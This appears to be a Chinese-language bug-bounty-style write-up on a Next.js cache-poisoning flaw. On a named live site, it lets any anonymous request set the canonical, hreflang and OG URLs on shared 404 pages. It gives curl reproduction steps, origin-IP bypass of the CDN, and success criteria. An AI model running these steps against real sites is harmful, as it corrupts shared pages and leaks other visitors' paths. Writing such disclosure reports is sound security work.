# Next.js SSR 404 语言缓存槽路径污染（canonical / hreflang / og:url）

## 1. 结论与适用面
- 404 页由 Next.js SSR 渲染，响应带 `x-nextjs-cache: HIT|STALE` 和 `ETag`。
- 缓存键只按 **locale（路径第一段）** 分槽，不含完整 path ⇒ 同 locale 的所有 404 共用一个槽。
- 槽位有 TTL（本例实测 ≈50s）。过期后的第一条请求走 STALE 并触发后台重渲染，重渲染以**该请求的路径**回填缓存。
- 随后该 locale 的任意 404 请求都是 HIT，页面里的
  - `<link rel="canonical" href="...">`
  - 11 条 `hreflang` alternate
  - `<meta property="og:url">`
  - `<meta name="twitter:url">`
  全部指向 A 的路径。
- 缓存槽在 3 个源站 pod 与 ALB 间共享，写入后所有入口/边缘可见；白标品牌 Host 的请求写进同一槽，主品牌访客读到该路径。
- 输入编码：路径经 percent-encode 和 HTML 实体转义（`"` → `%22`/`&quot;`，`<` → `%3c`/`&lt;`），**不构成 HTML 注入**；影响限于共享元数据 URL 被控制。

## 2. 复现步骤（只读，串行，间隔 ≥2s）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
H='https://www.mgbx.com'
# 1) 等槽位过期后首发（写入者 A）
curl -sS --noproxy '*' -A "$UA" -D /tmp/hA -o /tmp/bA "$H/vi/zz-a-$(date +%s)"
grep -i 'x-nextjs-cache\|etag' /tmp/hA        # 期望 STALE
# 2) 4s 后读（B，唯一路径）
curl -sS --noproxy '*' -A "$UA" -D /tmp/hB -o /tmp/bB "$H/vi/zz-b-$(date +%s)"
grep -i 'x-nextjs-cache' /tmp/hB              # 期望 HIT
grep -o 'canonical[^>]*' /tmp/bB
grep -o 'hreflang="[^"]*" href="[^"]*"' /tmp/bB | head
# 判据：以上 URL 全部是第 1 步的 zz-a-<ts>，第 2 步自身路径不出现

# 3) 全入口/多 pod 共享验证（写一次，多处读）
for ip in <POD_IP_1> <POD_IP_2> <ALB_IP>; do
  curl -sk --noproxy '*' --resolve "$HOST:443:$ip" -D - -o /tmp/p.html "$H/zh/zz-read-$RANDOM" | grep -i x-nextjs-cache
  grep -o 'canonical[^>]*' /tmp/p.html
done
# 4) TTL 判定：同一 locale 每 15s 轮询一次，记录 HIT/STALE 切换点
# 5) 跨品牌：用白标 Host 触发写、主品牌 Host 读（同一缓存槽）
```
（`$HOST` 为主站域名；源站 IP / CDN 分发域按实际替换。所有请求都不带 Cookie。）

## 3. 判据
- **成立**：B 的 404 体内 canonical、hreflang、og:url、twitter:url 均为 A 的路径，B 自身路径不出现；同一值在多个入口/边缘可读。
- **不成立**：B 体内是自己的路径（说明成了新的渲染者，未命中共享槽）；或只有边缘 HIT 但值是 A 的旧值（说明边缘未回源，需等边缘 TTL 或直打源站）。
- **TTL 判定**：连续轮询出现 HIT→STALE→HIT（值被换成本次触发路径）即确认重渲染回填。

## 4. 影响描述（写报告用）
- 404 页共享 SEO/OG 元数据 URL 被任意外部匿名者控制，可被持续抢注刷新；
- 跨用户请求路径泄漏（A 的路径出现在 B 的页面），并会被搜索/社交爬虫抓取；
- 跨品牌串页：白标站点的请求路径写进主品牌 404 页，反向亦然。
- 注意不要夸成 XSS：路径已 percent-encode + HTML 实体转义，CSP `script-src 'self' + sha256` 且无 `unsafe-inline`（实测阴性）。

## 5. 失败时的常见原因
1. 没落在 STALE 窗口：槽位刚被刷新 → 用 10~20s 轮询等过期，再首发唯一路径。
2. 走代理/系统 TUN 看到的是中间层合成响应 → `curl --noproxy '*'`。
3. 只测边缘没测源站：CloudFront 缓存可能仍未过期 → `--resolve` 源站 IP 直读。
4. 用带 Cookie 的浏览器测 → 可能命中个性化页或 CF 挑战，务必裸 curl。
5. 换 locale 忘重新抢窗口：每个语言前缀是独立槽。
6. 目标域被 ISP 按域名拦截 → 用其 CDN 分发域 + `-H 'Host: 目标域'`。